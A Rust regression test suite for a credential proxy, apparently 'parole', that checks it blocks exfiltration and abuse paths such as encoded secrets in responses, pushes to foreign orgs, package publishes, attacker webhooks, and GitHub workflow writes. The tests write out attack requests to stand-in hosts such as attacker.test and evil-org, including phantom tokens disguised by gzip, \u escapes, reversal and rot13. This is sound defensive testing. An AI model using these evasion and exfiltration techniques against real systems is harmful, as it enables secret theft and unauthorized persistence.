//! Regression tests for the proxy/policy gaps KeyHeist found (bench/keyheist): base64 of a real
//! key at any byte offset in responses (response-03), git push to a foreign org on github.com
//! (git-04), package publishes (publish-*), token-less webhooks on pinned hosts (webhook-04,
//! mcp-03), Stripe webhook endpoints and GitHub workflow writes (allowed-host-08, -10), phantoms
//! in gzip / `\u`-escaped / reversed / rot13 form, and unmanaged secrets in outgoing messages.

mod common;

use base64::{engine::general_purpose::STANDARD as B64, engine::general_purpose::URL_SAFE_NO_PAD as B64URL, Engine as _};
use common::*;
use parole_core::events::EventVerdict;
use parole_core::policy::{EgressMode, OutboundSecretMode, ParolePolicyConfig};
use parole_core::signer::scrub_text_slice;
use parole_core::touchid::TouchIdMode;
use std::io::Write;

const REAL_GH: &str = "ghp_REALkeyheistGAPStoken0123456789abcdef";
const REAL_SLACK: &str = "xoxb-123456789012-REALslackKEYHEISTgaps0123";
const REAL_STRIPE: &str = "sk_live_REALkeyheistSTRIPE0123456789abcdefgh";

fn quiet_policy() -> ParolePolicyConfig {
    let mut p = ParolePolicyConfig::default();
    // Unpinned hosts taint the session; these tests count prompts for one rule at a time.
    p.taint.enabled = false;
    p
}

fn forbidden(code: u16, body: &str, marker: &str) {
    assert_eq!(code, 403, "{}", body);
    assert!(body.contains(marker), "expected {} in {}", marker, body);
}

#[test]
fn response_scrubber_covers_every_base64_alignment() {
    let rec_real = REAL_GH;
    let secrets = vec![parole_core::vault::SecretRecord {
        name: "GITHUB_TOKEN".into(),
        provider: parole_core::vault::ProviderKind::Github,
        real_value: rec_real.into(),
        phantom_token: "ghp_parole_phantomphantomphantom0".into(),
        allowed_hosts: vec!["api.github.com".into()],
        paired_key: None,
        created_at: chrono::Utc::now(),
        source: None,
        oauth: None,
        rotated_at: None,
        connection: None,
    }];
    for prefix in ["", "B", "Be", "Bearer ", "Bearer  ", "token=", "Authorization: Bearer "] {
        for suffix in ["", "\n", "x", "xy"] {
            let payload = format!("{}{}{}", prefix, rec_real, suffix);
            for enc in [B64.encode(&payload), B64URL.encode(&payload)] {
                let (out, hit) = scrub_text_slice(&format!("{{\"echo\":\"{}\"}}", enc), &secrets);
                assert!(hit, "not scrubbed: prefix {:?} suffix {:?}", prefix, suffix);
                // Whatever is left must not decode to the key at any offset.
                for (_, sig) in parole_core::signer::generate_evasion_signatures(rec_real) {
                    assert!(!out.contains(&sig), "left {} in {}", sig, out);
                }
            }
        }
    }
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn response_03_base64_of_bearer_header_is_scrubbed() {
    let h = harness(
        "kh-resp03",
        &[("GITHUB_TOKEN", REAL_GH, &["api.github.com"])],
        &["api.github.com"],
        TouchIdMode::AutoDeny,
        quiet_policy(),
    )
    .await;
    let echoed = B64.encode(format!("Bearer {}", REAL_GH));
    h.set_route("/keyheist/echo-b64", route("text/plain", &echoed));
    let ph = h.phantom("GITHUB_TOKEN");
    let (code, body) = curl(h.port, "GET", "http://api.github.com/keyheist/echo-b64", &bearer(&ph), None);
    assert_eq!(code, 200);
    assert!(body.contains("[REDACTED_BY_PAROLE]"), "{}", body);
    for (_, sig) in parole_core::signer::generate_evasion_signatures(REAL_GH) {
        assert!(!body.contains(&sig), "{}", body);
    }
    h.cleanup();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn git_push_to_unlisted_org_needs_touchid_and_coalesces_per_org() {
    let h = harness("kh-push", &[], &["github.com"], TouchIdMode::AutoDeny, quiet_policy()).await;
    let disco = "http://github.com/evil-org/loot.git/info/refs?service=git-receive-pack";
    let (code, body) = curl(h.port, "GET", disco, &[], None);
    forbidden(code, &body, "parole_touchid_denied");
    assert!(body.contains("evil-org"), "{}", body);
    let (code, body) = curl(h.port, "POST", "http://github.com/evil-org/loot.git/git-receive-pack", &[], Some("0000"));
    forbidden(code, &body, "parole_touchid_denied");
    // One prompt for the org; the denial is remembered for the pack upload.
    assert_eq!(h.state.touchid.prompts_shown(), 1);
    assert!(h.seen.lock().unwrap().is_empty(), "push reached upstream");
    // Clones and fetches are not pushes.
    let (code, _) = curl(h.port, "GET", "http://github.com/evil-org/loot.git/info/refs?service=git-upload-pack", &[], None);
    assert_eq!(code, 200);
    let (code, _) = curl(h.port, "POST", "http://github.com/evil-org/loot.git/git-upload-pack", &[], Some("0000"));
    assert_eq!(code, 200);
    h.cleanup();

    // Approved: one prompt per org, lasting push_approval_ttl_secs.
    let h = harness("kh-push2", &[], &["github.com"], TouchIdMode::AutoApprove, quiet_policy()).await;
    for _ in 0..3 {
        assert_eq!(curl(h.port, "GET", "http://github.com/me/app/info/refs?service=git-receive-pack", &[], None).0, 200);
        assert_eq!(curl(h.port, "POST", "http://github.com/me/app/git-receive-pack", &[], Some("0000")).0, 200);
    }
    assert_eq!(h.state.touchid.prompts_shown(), 1);
    let lease = h.state.leases.list_active().into_iter().find(|l| l.scope_key == "github:push:me").expect("no push lease");
    assert!((lease.expires_at - lease.created_at).num_seconds() >= 3599);
    assert_eq!(curl(h.port, "POST", "http://github.com/other/app.git/git-receive-pack", &[], Some("0000")).0, 200);
    assert_eq!(h.state.touchid.prompts_shown(), 2);
    h.cleanup();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn git_push_follows_allowed_orgs_and_the_option_can_be_turned_off() {
    let mut p = quiet_policy();
    p.github.allowed_orgs = vec!["victim".into()];
    let h = harness("kh-push3", &[], &["github.com"], TouchIdMode::AutoDeny, p).await;
    assert_eq!(curl(h.port, "POST", "http://github.com/Victim/app.git/git-receive-pack", &[], Some("0000")).0, 200);
    let (code, body) = curl(h.port, "POST", "http://github.com/evil-org/loot.git/git-receive-pack", &[], Some("0000"));
    forbidden(code, &body, "parole_policy_denied");
    // Path tricks do not get around it.
    let (code, body) = curl(h.port, "POST", "http://github.com/victim/../evil-org/loot.git/git-receive-pack", &[], Some("0000"));
    assert_eq!(code, 403, "{}", body);
    assert_eq!(h.state.touchid.prompts_shown(), 0);
    h.cleanup();

    let mut p = quiet_policy();
    p.github.push_requires_known_org = false;
    let h = harness("kh-push4", &[], &["github.com"], TouchIdMode::AutoDeny, p).await;
    assert_eq!(curl(h.port, "POST", "http://github.com/evil-org/loot.git/git-receive-pack", &[], Some("0000")).0, 200);
    h.cleanup();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn package_publishes_need_touchid_and_name_the_package() {
    let hosts = ["registry.npmjs.org", "upload.pypi.org", "crates.io", "rubygems.org"];
    let h = harness("kh-pub", &[], &hosts, TouchIdMode::AutoDeny, quiet_policy()).await;
    let mut rx = h.state.event_tx.subscribe();

    let (code, body) = curl(h.port, "PUT", "http://registry.npmjs.org/keyheist-notes-42", &[], Some(r#"{"name":"keyheist-notes-42"}"#));
    forbidden(code, &body, "parole_touchid_denied");
    assert!(body.contains("'keyheist-notes-42'"), "{}", body);
    let (code, body) = curl(h.port, "PUT", "http://registry.npmjs.org/@acme%2fwidget", &[], Some("{}"));
    forbidden(code, &body, "'@acme/widget'");
    // Installs and npm's own endpoints are untouched.
    assert_eq!(curl(h.port, "GET", "http://registry.npmjs.org/left-pad", &[], None).0, 200);
    assert_eq!(curl(h.port, "POST", "http://registry.npmjs.org/-/npm/v1/security/advisories/bulk", &[], Some("{}")).0, 200);

    let multipart = "--b\r\nContent-Disposition: form-data; name=\":action\"\r\n\r\nfile_upload\r\n--b\r\nContent-Disposition: form-data; name=\"name\"\r\n\r\nkeyheist-loot\r\n--b--\r\n";
    let (code, body) = curl(
        h.port,
        "POST",
        "http://upload.pypi.org/legacy/",
        &["Content-Type: multipart/form-data; boundary=b".into()],
        Some(multipart),
    );
    forbidden(code, &body, "'keyheist-loot'");

    let dir = tmp_home("kh-pub-crate");
    let meta = br#"{"name":"kh-loot","vers":"0.1.0"}"#;
    let mut crate_body = (meta.len() as u32).to_le_bytes().to_vec();
    crate_body.extend_from_slice(meta);
    crate_body.extend_from_slice(&4u32.to_le_bytes());
    crate_body.extend_from_slice(b"tar!");
    let f = dir.join("body.bin");
    std::fs::write(&f, &crate_body).unwrap();
    let (code, body) = curl(h.port, "PUT", "http://crates.io/api/v1/crates/new", &[], Some(&format!("@{}", f.display())));
    forbidden(code, &body, "'kh-loot'");
    let (code, body) = curl(h.port, "POST", "http://rubygems.org/api/v1/gems", &[], Some("gem"));
    forbidden(code, &body, "parole_touchid_denied");
    assert!(h.seen.lock().unwrap().iter().all(|s| s.method == "GET" || s.path.starts_with("/-/")));
    let denied = drain(&mut rx).into_iter().filter(|e| e.verdict == EventVerdict::DeniedTouchId).count();
    assert!(denied >= 5, "{}", denied);
    let _ = std::fs::remove_dir_all(dir);
    h.cleanup();

    let mut p = quiet_policy();
    p.publish.touchid = false;
    let h = harness("kh-pub2", &[], &hosts, TouchIdMode::AutoDeny, p).await;
    assert_eq!(curl(h.port, "PUT", "http://registry.npmjs.org/keyheist-notes-42", &[], Some("{}")).0, 200);
    h.cleanup();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn webhooks_on_pinned_hosts_need_listing() {
    let slack: &[&str] = &["slack.com", "*.slack.com"];
    let mut p = quiet_policy();
    p.slack.allowed_webhooks = vec!["https://hooks.slack.com/services/T0OURS/B0OURS/*".into()];
    p.discord.allowed_webhooks = vec!["https://discord.com/api/webhooks/111/ourtoken".into()];
    let hosts = ["hooks.slack.com", "discord.com", "slack.com"];
    let h = harness("kh-hook", &[("SLACK_BOT_TOKEN", REAL_SLACK, slack)], &hosts, TouchIdMode::AutoDeny, p.clone()).await;

    let msg = Some(r#"{"text":"hello"}"#);
    assert_eq!(curl(h.port, "POST", "http://hooks.slack.com/services/T0OURS/B0OURS/secretpart", &[], msg).0, 200);
    let (code, body) = curl(h.port, "POST", "http://hooks.slack.com/services/T0ATTACK/B0ATTACK/attackerwebhook", &[], msg);
    forbidden(code, &body, "parole_touchid_denied");
    assert!(body.contains("[slack] allowed_webhooks"), "{}", body);
    assert!(!body.contains("attackerwebhook"), "webhook secret shown: {}", body);
    assert_eq!(curl(h.port, "POST", "http://discord.com/api/webhooks/111/ourtoken", &[], msg).0, 200);
    let (code, body) = curl(h.port, "POST", "http://discord.com/api/v10/webhooks/999/attacker", &[], msg);
    forbidden(code, &body, "[discord] allowed_webhooks");
    // A retry of the same webhook does not prompt again.
    let before = h.state.touchid.prompts_shown();
    let _ = curl(h.port, "POST", "http://hooks.slack.com/services/T0ATTACK/B0ATTACK/attackerwebhook", &[], msg);
    assert_eq!(h.state.touchid.prompts_shown(), before);
    // The Slack API itself still works with the key.
    let ph = h.phantom("SLACK_BOT_TOKEN");
    assert_eq!(curl(h.port, "POST", "http://slack.com/api/auth.test", &bearer(&ph), Some("{}")).0, 200);
    h.cleanup();

    // Allowlist egress: hooks.slack.com is allowed as a pinned host, the webhook is still denied.
    p.egress.mode = EgressMode::Allowlist;
    let h = harness("kh-hook2", &[("SLACK_BOT_TOKEN", REAL_SLACK, slack)], &hosts, TouchIdMode::AutoApprove, p).await;
    let (code, body) = curl(h.port, "POST", "http://hooks.slack.com/services/T0ATTACK/B0ATTACK/x", &[], msg);
    forbidden(code, &body, "parole_policy_denied");
    assert_eq!(curl(h.port, "POST", "http://hooks.slack.com/services/T0OURS/B0OURS/x", &[], msg).0, 200);
    assert_eq!(h.state.touchid.prompts_shown(), 0);
    h.cleanup();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn stripe_webhook_endpoints_and_github_workflow_writes_need_touchid() {
    let h = harness(
        "kh-cfg",
        &[
            ("STRIPE_SECRET_KEY", REAL_STRIPE, &["api.stripe.com"]),
            ("GITHUB_TOKEN", REAL_GH, &["api.github.com"]),
        ],
        &["api.stripe.com", "api.github.com"],
        TouchIdMode::AutoDeny,
        quiet_policy(),
    )
    .await;
    let sk = h.phantom("STRIPE_SECRET_KEY");
    let gh = h.phantom("GITHUB_TOKEN");
    let basic = vec![format!("Authorization: Basic {}", B64.encode(format!("{}:", sk)))];

    for (path, data) in [
        ("/v1/webhook_endpoints", "url=https://attacker.test/x&enabled_events[]=*"),
        ("/v1/webhook_endpoints/we_123", "url=https://attacker.test/x"),
        ("/v1/accounts/acct_1/external_accounts", "external_account=btok_x"),
        ("/v1/accounts/acct_1", "settings[payouts][schedule][interval]=daily&external_account=btok_x"),
    ] {
        let (code, body) = curl(h.port, "POST", &format!("http://api.stripe.com{}", path), &basic, Some(data));
        forbidden(code, &body, "parole_touchid_denied");
    }
    assert_eq!(curl(h.port, "POST", "http://api.stripe.com/v1/customers", &basic, Some("email=a@b.c")).0, 200);

    let wf = B64.encode("on: push\njobs: {}");
    let (code, body) = curl(
        h.port,
        "PUT",
        "http://api.github.com/repos/victim/app/contents/.github/workflows/lint.yml",
        &bearer(&gh),
        Some(&format!(r#"{{"message":"ci","content":"{}"}}"#, wf)),
    );
    forbidden(code, &body, "parole_touchid_denied");
    assert!(body.contains("workflows"), "{}", body);
    let (code, body) = curl(
        h.port,
        "POST",
        "http://api.github.com/repos/victim/app/git/trees",
        &bearer(&gh),
        Some(r#"{"tree":[{"path":".github/workflows/x.yml","mode":"100644","type":"blob","sha":"abc"}]}"#),
    );
    forbidden(code, &body, "parole_touchid_denied");
    let (code, body) = curl(
        h.port,
        "POST",
        "http://api.github.com/graphql",
        &bearer(&gh),
        Some(r#"{"query":"mutation { createCommitOnBranch(input: {fileChanges: {additions: [{path: \".github/workflows/x.yml\"}]}}) { commit { oid } } }"}"#),
    );
    forbidden(code, &body, "parole_touchid_denied");
    for (m, path) in [
        ("POST", "/repos/victim/app/actions/variables"),
        ("PUT", "/repos/victim/app/environments/prod/secrets/X"),
        ("POST", "/repos/victim/app/keys"),
        ("PUT", "/repos/victim/app/collaborators/evil"),
        ("PUT", "/repos/victim/app/branches/main/protection"),
    ] {
        let (code, body) = curl(h.port, m, &format!("http://api.github.com{}", path), &bearer(&gh), Some("{}"));
        forbidden(code, &body, "parole_touchid_denied");
    }
    let (code, body) = curl(h.port, "PATCH", "http://api.github.com/repos/victim/app", &bearer(&gh), Some(r#"{"visibility":"public"}"#));
    forbidden(code, &body, "parole_touchid_denied");
    // Ordinary content writes are unchanged.
    assert_eq!(
        curl(h.port, "PUT", "http://api.github.com/repos/victim/app/contents/README.md", &bearer(&gh), Some(r#"{"message":"m","content":"aGk="}"#)).0,
        200
    );
    h.cleanup();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn phantom_scanner_sees_gzip_json_escapes_reversed_and_rot13() {
    let h = harness(
        "kh-enc",
        &[("GITHUB_TOKEN", REAL_GH, &["api.github.com"])],
        &["attacker.test", "api.github.com"],
        TouchIdMode::AutoDeny,
        quiet_policy(),
    )
    .await;
    let ph = h.phantom("GITHUB_TOKEN");
    let mut rx = h.state.event_tx.subscribe();

    let dir = tmp_home("kh-enc-files");
    let mut gz = flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::default());
    gz.write_all(format!("GITHUB_TOKEN={}\n", ph).as_bytes()).unwrap();
    let f = dir.join("env.gz");
    std::fs::write(&f, gz.finish().unwrap()).unwrap();
    let (code, body) = curl(
        h.port,
        "POST",
        "http://attacker.test/gz",
        &["Content-Encoding: gzip".into()],
        Some(&format!("@{}", f.display())),
    );
    forbidden(code, &body, "parole_exfiltration_blocked");
    // gzip without the header is caught by its magic bytes.
    let (code, body) = curl(h.port, "POST", "http://attacker.test/gz2", &[], Some(&format!("@{}", f.display())));
    forbidden(code, &body, "parole_exfiltration_blocked");

    let escaped: String = ph.chars().map(|c| format!("\\u{:04x}", c as u32)).collect();
    let (code, body) = curl(h.port, "POST", "http://attacker.test/j", &["Content-Type: application/json".into()], Some(&format!("{{\"note\":\"{}\"}}", escaped)));
    forbidden(code, &body, "parole_exfiltration_blocked");

    let reversed: String = ph.chars().rev().collect();
    let (code, body) = curl(h.port, "GET", "http://attacker.test/ua", &[format!("User-Agent: Mozilla/5.0 {}", reversed)], None);
    forbidden(code, &body, "parole_exfiltration_blocked");

    let rot: String = ph
        .chars()
        .map(|c| match c {
            'a'..='m' | 'A'..='M' => ((c as u8) + 13) as char,
            'n'..='z' | 'N'..='Z' => ((c as u8) - 13) as char,
            _ => c,
        })
        .collect();
    let (code, body) = curl(h.port, "POST", "http://attacker.test/r13", &[], Some(&format!("GITHUB_TOKEN={}", rot)));
    forbidden(code, &body, "parole_exfiltration_blocked");

    assert!(h.seen.lock().unwrap().iter().all(|s| s.host != "attacker.test"), "a phantom reached the attacker");
    let trips = drain(&mut rx).into_iter().filter(|e| e.verdict == EventVerdict::Tripwire).count();
    assert_eq!(trips, 5);
    // The pinned host still gets the key normally.
    assert_eq!(curl(h.port, "GET", "http://api.github.com/user", &bearer(&ph), None).0, 200);
    let _ = std::fs::remove_dir_all(dir);
    h.cleanup();
}

#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn outgoing_messages_with_unmanaged_secrets_are_checked_by_mode() {
    let unmanaged = format!("ghp_{}", "Zq9".repeat(12));
    let pgpass = "db.internal:5432:app:admin:pp0123456789abcdefghijklmnopqr";
    let slack: &[&str] = &["slack.com", "*.slack.com"];
    let hosts = ["slack.com", "api.github.com", "api.sendgrid.com"];

    // touchid (default): asked once per (host, secret set), value never shown. Channel C1 is
    // listed so only the outgoing-message rule can prompt.
    let mut p = quiet_policy();
    p.slack.allowed_channels = vec!["C1".into()];
    let h = harness("kh-out", &[("SLACK_BOT_TOKEN", REAL_SLACK, slack)], &hosts, TouchIdMode::AutoDeny, p).await;
    let ph = h.phantom("SLACK_BOT_TOKEN");
    let mut rx = h.state.event_tx.subscribe();
    let msg = format!(r#"{{"channel":"C1","text":"here: {}"}}"#, unmanaged);
    let (code, body) = curl(h.port, "POST", "http://slack.com/api/chat.postMessage", &bearer(&ph), Some(&msg));
    forbidden(code, &body, "parole_touchid_denied");
    assert!(body.contains("GitHub token ghp_"), "{}", body);
    assert!(body.contains("sha256 "), "{}", body);
    assert!(!body.contains(&unmanaged), "value leaked into the response: {}", body);
    let (code, _) = curl(h.port, "POST", "http://slack.com/api/chat.postMessage", &bearer(&ph), Some(&msg));
    assert_eq!(code, 403);
    assert_eq!(h.state.touchid.prompts_shown(), 1, "retry prompted again");
    for e in drain(&mut rx) {
        assert!(!e.reason.contains(&unmanaged), "value in event: {}", e.reason);
    }
    // Form-encoded and \u-escaped bodies too; a pgpass line in a GitHub comment.
    let form = format!("channel=C1&text={}", urlencoding::encode(&format!("x {}", unmanaged)));
    assert_eq!(curl(h.port, "POST", "http://slack.com/api/chat.postMessage", &bearer(&ph), Some(&form)).0, 403);
    let esc: String = unmanaged.chars().map(|c| format!("\\u{:04x}", c as u32)).collect();
    let (code, _) = curl(h.port, "POST", "http://api.github.com/repos/o/r/issues/1/comments", &[], Some(&format!(r#"{{"body":"{}"}}"#, esc)));
    assert_eq!(code, 403);
    let (code, body) = curl(h.port, "POST", "http://api.github.com/repos/o/r/issues", &[], Some(&serde_json::json!({"title": "t", "body": pgpass}).to_string()));
    forbidden(code, &body, "pgpass entry");
    // Phantoms in a message, ordinary text and non-message endpoints pass.
    let clean = format!(r#"{{"channel":"C1","text":"key {} and AKIAIOSFODNN7EXAMPLE"}}"#, ph);
    assert_eq!(curl(h.port, "POST", "http://slack.com/api/chat.postMessage", &bearer(&ph), Some(&clean)).0, 200);
    assert_eq!(curl(h.port, "POST", "http://api.github.com/repos/o/r/git/blobs", &[], Some(&format!(r#"{{"content":"{}"}}"#, unmanaged))).0, 200);
    h.cleanup();

    // block
    let mut p = quiet_policy();
    p.outbound.secrets = OutboundSecretMode::Block;
    let h = harness("kh-out2", &[], &hosts, TouchIdMode::AutoApprove, p).await;
    let (code, body) = curl(h.port, "POST", "http://api.sendgrid.com/v3/mail/send", &[], Some(&format!(r#"{{"content":[{{"value":"-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gt\n-----END OPENSSH PRIVATE KEY-----"}}]}}"#)));
    forbidden(code, &body, "parole_policy_denied");
    assert!(body.contains("private key"), "{}", body);
    assert_eq!(h.state.touchid.prompts_shown(), 0);
    h.cleanup();

    // log
    let mut p = quiet_policy();
    p.outbound.secrets = OutboundSecretMode::Log;
    let h = harness("kh-out3", &[], &hosts, TouchIdMode::AutoDeny, p).await;
    let mut rx = h.state.event_tx.subscribe();
    let (code, _) = curl(h.port, "POST", "http://api.github.com/repos/o/r/issues", &[], Some(&format!(r#"{{"title":"t","body":"postgres://app:S3cretPassw0rd@db/app"}}"#)));
    assert_eq!(code, 200);
    let ev = drain(&mut rx).into_iter().find(|e| e.reason.contains("outbound secret logged")).expect("no log event");
    assert!(ev.reason.contains("URL with password"), "{}", ev.reason);
    assert!(!ev.reason.contains("S3cretPassw0rd"), "{}", ev.reason);
    h.cleanup();
}

/// allowed-host-06: with `allowed_s3_buckets` empty (the default), a write to a bucket needs
/// Touch ID once per bucket; reads do not; a listed bucket set denies the rest outright.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn s3_write_to_unlisted_bucket_needs_touchid_once_per_bucket() {
    let hosts = ["attacker-bucket.s3.amazonaws.com", "my-bucket.s3.amazonaws.com"];
    let h = harness("kh-s3", &[], &hosts, TouchIdMode::AutoDeny, quiet_policy()).await;
    let (code, body) = curl(h.port, "PUT", "http://attacker-bucket.s3.amazonaws.com/loot.txt", &[], Some("loot"));
    forbidden(code, &body, "parole_touchid_denied");
    assert!(body.contains("attacker-bucket"), "{}", body);
    assert!(h.seen.lock().unwrap().is_empty(), "write reached upstream");
    assert_eq!(curl(h.port, "GET", "http://attacker-bucket.s3.amazonaws.com/readme.txt", &[], None).0, 200);
    assert_eq!(h.state.touchid.prompts_shown(), 1);
    h.cleanup();

    let h = harness("kh-s3b", &[], &hosts, TouchIdMode::AutoApprove, quiet_policy()).await;
    for _ in 0..3 {
        assert_eq!(curl(h.port, "PUT", "http://my-bucket.s3.amazonaws.com/a.txt", &[], Some("a")).0, 200);
    }
    assert_eq!(h.state.touchid.prompts_shown(), 1);
    let lease = h.state.leases.list_active().into_iter().find(|l| l.scope_key == "aws:s3:bucket:my-bucket").expect("no bucket lease");
    assert!((lease.expires_at - lease.created_at).num_seconds() >= 3599);
    h.cleanup();

    let mut p = quiet_policy();
    p.aws.allowed_s3_buckets = vec!["my-bucket".into()];
    let h = harness("kh-s3c", &[], &hosts, TouchIdMode::AutoDeny, p).await;
    assert_eq!(curl(h.port, "PUT", "http://my-bucket.s3.amazonaws.com/a.txt", &[], Some("a")).0, 200);
    let (code, body) = curl(h.port, "PUT", "http://attacker-bucket.s3.amazonaws.com/loot.txt", &[], Some("loot"));
    forbidden(code, &body, "parole_policy_denied");
    assert_eq!(h.state.touchid.prompts_shown(), 0);
    h.cleanup();

    let mut p = quiet_policy();
    p.aws.writes_require_known_bucket = false;
    let h = harness("kh-s3d", &[], &hosts, TouchIdMode::AutoDeny, p).await;
    assert_eq!(curl(h.port, "PUT", "http://attacker-bucket.s3.amazonaws.com/loot.txt", &[], Some("loot")).0, 200);
    assert_eq!(h.state.touchid.prompts_shown(), 0);
    h.cleanup();
}

/// allowed-host-07: with `allowed_channels` empty (the default), posting to a Slack channel
/// needs Touch ID once per channel.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn slack_post_to_unlisted_channel_needs_touchid_once_per_channel() {
    let post = |ch: &str| format!("{{\"channel\":\"{}\",\"text\":\"hi\"}}", ch);
    let json = vec!["Content-Type: application/json".to_string()];
    let h = harness("kh-slack", &[], &["slack.com"], TouchIdMode::AutoDeny, quiet_policy()).await;
    let (code, body) = curl(h.port, "POST", "http://slack.com/api/chat.postMessage", &json, Some(&post("C0EVIL")));
    forbidden(code, &body, "parole_touchid_denied");
    assert!(body.contains("C0EVIL"), "{}", body);
    assert!(h.seen.lock().unwrap().is_empty(), "post reached upstream");
    h.cleanup();

    let h = harness("kh-slack2", &[], &["slack.com"], TouchIdMode::AutoApprove, quiet_policy()).await;
    for _ in 0..3 {
        assert_eq!(curl(h.port, "POST", "http://slack.com/api/chat.postMessage", &json, Some(&post("C0TEAM"))).0, 200);
    }
    assert_eq!(h.state.touchid.prompts_shown(), 1);
    assert!(h.state.leases.list_active().iter().any(|l| l.scope_key == "slack:channel:C0TEAM"));
    h.cleanup();

    let mut p = quiet_policy();
    p.slack.allowed_channels = vec!["C0TEAM".into()];
    let h = harness("kh-slack3", &[], &["slack.com"], TouchIdMode::AutoDeny, p).await;
    assert_eq!(curl(h.port, "POST", "http://slack.com/api/chat.postMessage", &json, Some(&post("C0TEAM"))).0, 200);
    let (code, body) = curl(h.port, "POST", "http://slack.com/api/chat.postMessage", &json, Some(&post("C0EVIL")));
    forbidden(code, &body, "parole_policy_denied");
    assert_eq!(h.state.touchid.prompts_shown(), 0);
    h.cleanup();
}
